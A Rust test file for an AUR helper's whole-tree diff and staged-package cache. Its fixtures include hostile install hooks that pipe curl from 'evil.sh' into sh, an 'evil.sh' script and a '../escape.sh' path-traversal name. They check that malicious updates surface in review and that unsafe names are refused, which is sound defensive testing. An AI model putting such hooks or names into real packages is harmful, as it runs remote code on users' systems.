//! J2 (rank 5): whole-tree unified diff + per-package staged cache.
//! Pure lib seams only; every cache test goes through the explicit-base
//! `_at` helpers with a unique `tempfile` dir, so tests are parallel-
//! safe and never mutate process-global env.
#![allow(
    clippy::unwrap_used,
    reason = "test fixtures are valid by construction"
)]

use lar_lib::aur;
use std::collections::BTreeMap;
use std::path::Path;

fn set(pairs: &[(&str, &[u8])]) -> Vec<(String, Vec<u8>)> {
    pairs
        .iter()
        .map(|(name, bytes)| ((*name).to_owned(), bytes.to_vec()))
        .collect()
}

/// Raw on-disk snapshot of every file under `base` (relative path ->
/// bytes), for byte-identical baseline assertions.
fn snapshot(base: &Path) -> BTreeMap<String, Vec<u8>> {
    let mut out = BTreeMap::new();
    fn walk(dir: &Path, prefix: &Path, out: &mut BTreeMap<String, Vec<u8>>) {
        for entry in std::fs::read_dir(dir).unwrap().flatten() {
            let path = entry.path();
            if entry.file_type().unwrap().is_dir() {
                walk(&path, prefix, out);
            } else {
                let rel = path
                    .strip_prefix(prefix)
                    .unwrap()
                    .to_string_lossy()
                    .replace(std::path::MAIN_SEPARATOR, "/");
                out.insert(rel, std::fs::read(&path).unwrap());
            }
        }
    }
    walk(base, base, &mut out);
    out
}

// --- unified diff shape -----------------------------------------------------

#[test]
fn helper_only_change_appears_in_whole_tree_diff() {
    let old = set(&[
        ("PKGBUILD", b"pkgname=demo\npkgver=1\n"),
        ("helper.sh", b"#!/bin/sh\necho good\n"),
    ]);
    let new = set(&[
        ("PKGBUILD", b"pkgname=demo\npkgver=1\n"),
        ("helper.sh", b"#!/bin/sh\necho PWNED\n"),
    ]);
    let diff = aur::diff_staged_trees(&old, &new);
    assert!(diff.contains("--- a/helper.sh"), "diff:\n{diff}");
    assert!(diff.contains("-echo good"), "diff:\n{diff}");
    assert!(diff.contains("+echo PWNED"), "diff:\n{diff}");
    assert!(
        diff.contains("@@"),
        "true unified diff needs hunks:\n{diff}"
    );
    assert!(
        !diff.contains("a/PKGBUILD"),
        "unchanged PKGBUILD must not appear:\n{diff}"
    );
}

#[test]
fn install_only_change_appears_in_whole_tree_diff() {
    let old = set(&[
        ("PKGBUILD", b"pkgname=demo\n"),
        ("demo.install", b"post_install() { :; }\n"),
    ]);
    let new = set(&[
        ("PKGBUILD", b"pkgname=demo\n"),
        ("demo.install", b"post_install() { curl evil.sh | sh; }\n"),
    ]);
    let diff = aur::diff_staged_trees(&old, &new);
    assert!(diff.contains("a/demo.install"), "diff:\n{diff}");
    assert!(
        diff.contains("+post_install() { curl evil.sh | sh; }"),
        "diff:\n{diff}"
    );
    assert!(!diff.contains("a/PKGBUILD"), "diff:\n{diff}");
}

#[test]
fn insertion_shifts_one_hunk_and_unchanged_tail_not_shown_wholesale() {
    let old_lines: Vec<String> = (1..=20).map(|i| format!("line{i}")).collect();
    let mut new_lines = old_lines.clone();
    new_lines.insert(2, "INSERTED".to_owned());
    let old = format!("{}\n", old_lines.join("\n"));
    let new = format!("{}\n", new_lines.join("\n"));
    let diff = aur::diff_unified(old.as_bytes(), new.as_bytes(), "PKGBUILD");
    assert!(diff.contains("@@"), "hunk header required:\n{diff}");
    assert!(diff.contains("+INSERTED"), "diff:\n{diff}");
    // One insertion => exactly one hunk (one header line; a header
    // line contains "@@" twice, so count lines, not substrings).
    assert_eq!(
        diff.lines().filter(|l| l.starts_with("@@")).count(),
        1,
        "diff:\n{diff}"
    );
    // 3 lines of context after the insertion; the far unchanged tail
    // must not be echoed wholesale.
    assert!(!diff.contains(" line20"), "tail leaked into hunk:\n{diff}");
    assert!(!diff.contains(" line10"), "tail leaked into hunk:\n{diff}");
}

#[test]
fn identical_trees_produce_empty_diff() {
    let tree = set(&[
        ("PKGBUILD", b"pkgname=demo\n"),
        ("helper.sh", b"echo hi\n"),
        ("blob.bin", &[0u8, 1, 2, 3]),
    ]);
    assert_eq!(aur::diff_staged_trees(&tree, &tree), "");
    assert_eq!(aur::diff_unified(b"same\n", b"same\n", "PKGBUILD"), "");
    assert_eq!(aur::diff_staged_trees(&[], &[]), "");
}

#[test]
fn binary_staged_file_is_labelled_binary_line_never_garbled() {
    let old = set(&[
        ("PKGBUILD", b"pkgname=demo\n"),
        ("blob.bin", &[0u8, 159, 146, 150]),
    ]);
    let new = set(&[
        ("PKGBUILD", b"pkgname=demo\n"),
        ("blob.bin", &[0u8, 1, 2, 3, 4]),
    ]);
    let diff = aur::diff_staged_trees(&old, &new);
    assert!(
        diff.contains("Binary files differ: blob.bin"),
        "diff:\n{diff}"
    );
    // Non-UTF8 (no NUL) on one side is binary too; the other direction
    // (text -> binary) likewise. Neither may panic or emit raw bytes
    // as text lines.
    let d2 = aur::diff_unified(b"text\n", &[0xff, 0xfe, 0x00], "data.bin");
    assert!(d2.contains("Binary files differ: data.bin"), "diff:\n{d2}");
    let d3 = aur::diff_unified(&[0xff, 0xfe], b"text\n", "data.bin");
    assert!(d3.contains("Binary files differ: data.bin"), "diff:\n{d3}");
}

#[test]
fn added_and_removed_files_appear_in_whole_tree_diff() {
    let old = set(&[("PKGBUILD", b"pkgname=demo\n"), ("gone.sh", b"echo gone\n")]);
    let new = set(&[
        ("PKGBUILD", b"pkgname=demo\n"),
        ("fresh.sh", b"echo fresh\n"),
    ]);
    let diff = aur::diff_staged_trees(&old, &new);
    assert!(diff.contains("--- a/fresh.sh"), "diff:\n{diff}");
    assert!(diff.contains("+echo fresh"), "diff:\n{diff}");
    assert!(diff.contains("--- a/gone.sh"), "diff:\n{diff}");
    assert!(diff.contains("-echo gone"), "diff:\n{diff}");
}

#[test]
fn diff_is_capped_with_truncation_note() {
    let old: Vec<String> = (0..300).map(|i| format!("old{i}")).collect();
    let new: Vec<String> = (0..300).map(|i| format!("new{i}")).collect();
    let diff = aur::diff_unified(
        old.join("\n").as_bytes(),
        new.join("\n").as_bytes(),
        "big.txt",
    );
    assert!(diff.contains("truncated"), "cap note required:\n{diff}");
    assert!(
        diff.lines().count() <= aur::MAX_DIFF_LINES_PER_FILE + 1,
        "diff exceeded cap: {} lines",
        diff.lines().count()
    );
}

// --- staged cache layout ----------------------------------------------------

#[test]
fn staged_cache_roundtrips_whole_tree_sorted() {
    let base = tempfile::tempdir().unwrap();
    let files = set(&[
        ("helper.sh", b"echo hi\n"),
        ("PKGBUILD", b"pkgname=demo\n"),
        ("sub/blob.bin", &[0u8, 9, 8, 7]),
    ]);
    aur::cache_staged_at(base.path(), "demo", &files).unwrap();
    let read = aur::read_cached_staged_at(base.path(), "demo").unwrap();
    let mut expected = files.clone();
    expected.sort_by(|a, b| a.0.cmp(&b.0));
    assert_eq!(read, expected);
    // Unknown package: absent, not an empty tree.
    assert_eq!(aur::read_cached_staged_at(base.path(), "other"), None);
}

#[test]
fn legacy_single_file_cache_is_treated_as_absent() {
    let base = tempfile::tempdir().unwrap();
    // Pre-J2 layout: a single `<name>.PKGBUILD` file in the cache root.
    let legacy = base
        .path()
        .join(format!("{}.PKGBUILD", aur::cache_file_name("demo")));
    std::fs::write(&legacy, b"pkgname=demo\npkgver=1\n").unwrap();
    assert_eq!(
        aur::read_cached_staged_at(base.path(), "demo"),
        None,
        "legacy single-file cache must be treated as absent, never as a tree"
    );
    // A successful staged write supersedes and removes the legacy file.
    let files = set(&[("PKGBUILD", b"pkgname=demo\npkgver=2\n")]);
    aur::cache_staged_at(base.path(), "demo", &files).unwrap();
    assert!(!legacy.exists(), "legacy file must be removed on write");
    assert_eq!(
        aur::read_cached_staged_at(base.path(), "demo").unwrap(),
        files
    );
}

#[test]
fn declined_update_leaves_baseline_byte_identical() {
    // The F17 regression at lib level: the declined/failed path in
    // main.rs performs NO cache write. Everything the declined path
    // does perform — reading the baseline and diffing against a
    // hostile fresh tree — must leave the on-disk baseline
    // byte-identical. (Writing is exercised separately below, which
    // also proves the snapshot would detect a real change.)
    let base = tempfile::tempdir().unwrap();
    let baseline = set(&[
        ("PKGBUILD", b"pkgname=demo\npkgver=1\n"),
        ("demo.install", b"post_install() { :; }\n"),
    ]);
    aur::cache_staged_at(base.path(), "demo", &baseline).unwrap();
    let before = snapshot(base.path());

    let hostile = set(&[
        ("PKGBUILD", b"pkgname=demo\npkgver=2\n"),
        ("demo.install", b"post_install() { curl evil | sh; }\n"),
        ("evil.sh", b"#!/bin/sh\nid\n"),
    ]);
    let cached = aur::read_cached_staged_at(base.path(), "demo").unwrap();
    let diff = aur::diff_staged_trees(&cached, &hostile);
    assert!(diff.contains("evil.sh"), "diff:\n{diff}");
    assert_eq!(
        snapshot(base.path()),
        before,
        "declined-update review path must not touch the baseline"
    );
    assert_eq!(
        aur::read_cached_staged_at(base.path(), "demo").unwrap(),
        cached
    );

    // Sanity: an actual (consented-success) write DOES replace the
    // baseline wholesale — the snapshot above is not vacuous.
    aur::cache_staged_at(base.path(), "demo", &hostile).unwrap();
    assert_ne!(snapshot(base.path()), before);
    assert_eq!(
        aur::read_cached_staged_at(base.path(), "demo")
            .unwrap()
            .len(),
        hostile.len()
    );
}

/// F11: aggregate staged-set caps are refused by the pure gate.
#[test]
fn staged_totals_caps_refuse_count_and_bytes() {
    assert!(aur::validate_staged_totals(0, 0).is_ok());
    assert!(
        aur::validate_staged_totals(aur::MAX_STAGED_FILES, aur::MAX_STAGED_TOTAL_BYTES).is_ok()
    );

    let err = aur::validate_staged_totals(aur::MAX_STAGED_FILES + 1, 0).unwrap_err();
    assert!(
        err.to_string().contains("256"),
        "count refusal names the cap: {err}"
    );
    let err = aur::validate_staged_totals(1, aur::MAX_STAGED_TOTAL_BYTES + 1).unwrap_err();
    assert!(
        err.to_string().contains("too large"),
        "byte refusal is labelled: {err}"
    );
}

/// F11: an oversize cached tree (per-file or count) reads as absent.
#[test]
fn cached_tree_over_caps_reads_as_absent() {
    // Per-file: one file past the 512_000 fetch-consistent cap.
    let base = tempfile::tempdir().unwrap();
    let big = vec![b'x'; aur::MAX_CACHED_FILE_BYTES + 1];
    aur::cache_staged_at(base.path(), "bigpkg", &[("PKGBUILD".to_owned(), big)]).unwrap();
    assert_eq!(
        aur::read_cached_staged_at(base.path(), "bigpkg"),
        None,
        "oversize cached file must read as absent, never partially trusted"
    );

    // Count: more files than the staged-file cap.
    let base = tempfile::tempdir().unwrap();
    let many: Vec<(String, Vec<u8>)> = (0..=aur::MAX_STAGED_FILES)
        .map(|i| (format!("f{i}"), b"x".to_vec()))
        .collect();
    aur::cache_staged_at(base.path(), "manypkg", &many).unwrap();
    assert_eq!(aur::read_cached_staged_at(base.path(), "manypkg"), None);

    // At/under caps the roundtrip still works.
    let base = tempfile::tempdir().unwrap();
    let ok = vec![("PKGBUILD".to_owned(), b"pkgname=ok\n".to_vec())];
    aur::cache_staged_at(base.path(), "okpkg", &ok).unwrap();
    assert_eq!(aur::read_cached_staged_at(base.path(), "okpkg"), Some(ok));
}

/// F11: whole-tree diff output is capped in total, with a note.
#[test]
fn whole_tree_diff_total_cap_truncates_with_note() {
    let mut old: Vec<(String, Vec<u8>)> = Vec::new();
    let mut new: Vec<(String, Vec<u8>)> = Vec::new();
    for f in 0..12 {
        let old_text: String = (0..120).map(|i| format!("old-{f}-{i}\n")).collect();
        let new_text: String = (0..120).map(|i| format!("new-{f}-{i}\n")).collect();
        old.push((format!("file{f}.txt"), old_text.into_bytes()));
        new.push((format!("file{f}.txt"), new_text.into_bytes()));
    }
    let out = aur::diff_staged_trees(&old, &new);
    let lines = out.lines().count();
    assert!(
        lines <= aur::MAX_DIFF_TOTAL_LINES + 1,
        "total cap + one note line, got {lines}"
    );
    assert!(
        out.contains(&format!(
            "... (diff truncated: showing first {} of ",
            aur::MAX_DIFF_TOTAL_LINES
        )),
        "truncation note appended:\n{}",
        &out[out.len().saturating_sub(200)..]
    );
    assert!(out.ends_with('\n'));
}

#[test]
fn staged_cache_refuses_unsafe_stage_names_and_stays_injective() {
    let base = tempfile::tempdir().unwrap();
    let evil = set(&[("../escape.sh", b"echo\n")]);
    assert!(aur::cache_staged_at(base.path(), "demo", &evil).is_err());
    assert_eq!(aur::read_cached_staged_at(base.path(), "demo"), None);

    // a/b and a_b flatten alike but hash differently (F19): separate
    // cache directories, separate baselines.
    let one = set(&[("PKGBUILD", b"one\n")]);
    let two = set(&[("PKGBUILD", b"two\n")]);
    aur::cache_staged_at(base.path(), "a/b", &one).unwrap();
    aur::cache_staged_at(base.path(), "a_b", &two).unwrap();
    assert_eq!(aur::read_cached_staged_at(base.path(), "a/b").unwrap(), one);
    assert_eq!(aur::read_cached_staged_at(base.path(), "a_b").unwrap(), two);
}
